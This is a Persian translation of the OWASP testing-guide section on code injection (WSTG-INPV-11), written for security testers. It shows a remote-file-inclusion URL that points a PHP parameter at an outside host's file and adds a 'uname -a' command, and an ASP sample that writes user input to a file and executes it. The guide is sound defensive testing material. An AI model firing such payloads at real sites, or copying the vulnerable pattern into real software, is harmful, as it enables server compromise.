# آزمایش تزریق کد

*Testing for Code Injection*

|شناسه          |
|------------|
|WSTG-INPV-11|

## خلاصه

این بخش توضیح می‌دهد که چگونه یک آزمایش‌کننده می‌تواند بررسی کند که آیا وارد کردن کد به‌عنوان ورودی در یک صفحه وب و اجرای آن توسط وب‌سرور ممکن است یا خیر.

در آزمایش [تزریق کد](https://owasp.org/www-community/attacks/Code_Injection)، یک آزمایش‌کننده ورودی‌ای ارسال می‌کند که توسط وب‌سرور به‌عنوان کد پویا یا به‌عنوان یک فایل گنجانده‌شده پردازش می‌شود. این آزمایش‌ها می‌توانند موتورهای اسکریپت‌نویسی مختلف سمت سرور، مانند ASP یا PHP، را هدف قرار دهند. برای محافظت در برابر این حملات، باید اعتبارسنجی ورودی مناسب و شیوه‌های کدگذاری امن به کار گرفته شود.

## اهداف آزمایش

- نقاط تزریقی را که در آن‌ها می‌توانید کد را در برنامه تزریق کنید شناسایی کنید.
- شدت تزریق را ارزیابی کنید.

## روش انجام آزمایش

### آزمایش جعبه‌سیاه

#### آزمایش آسیب‌پذیری‌های تزریق PHP

با استفاده از رشته پرس‌وجو (querystring)، آزمایش‌کننده می‌تواند کد (در این مثال، یک URL مخرب) تزریق کند تا به‌عنوان بخشی از فایل گنجانده‌شده پردازش شود:

`http://www.example.com/uptime.php?pin=http://www.example2.com/packx1/cs.jpg?&cmd=uname%20-a`

> URL مخرب به‌عنوان پارامتری برای صفحه PHP پذیرفته می‌شود که بعداً از آن مقدار در یک فایل گنجانده‌شده استفاده خواهد کرد.

### آزمایش جعبه‌خاکستری

#### آزمایش آسیب‌پذیری‌های تزریق کد ASP

کد ASP را برای ورودی کاربری که در توابع اجرا استفاده می‌شود بررسی کنید. آیا کاربر می‌تواند فرمان‌هایی را در فیلد ورودی داده (Data) وارد کند؟ در اینجا، کد ASP ورودی را در یک فایل ذخیره می‌کند و سپس آن را اجرا می‌کند:

```asp
<%
If not isEmpty(Request( "Data" ) ) Then
Dim fso, f
'User input Data is written to a file named data.txt
Set fso = CreateObject("Scripting.FileSystemObject")
Set f = fso.OpenTextFile(Server.MapPath( "data.txt" ), 8, True)
f.Write Request("Data") & vbCrLf
f.close
Set f = nothing
Set fso = Nothing

'Data.txt is executed
Server.Execute( "data.txt" )

Else
%>

<form>
<input name="Data" /><input type="submit" name="Enter Data" />

</form>
<%
End If
%>)))
```

### منابع

- [Security Focus](http://www.securityfocus.com)
- [Insecure.org](http://www.insecure.org)
- [Wikipedia](http://www.wikipedia.org)
- [Reviewing Code for OS Injection](https://wiki.owasp.org/index.php/OS_Injection)
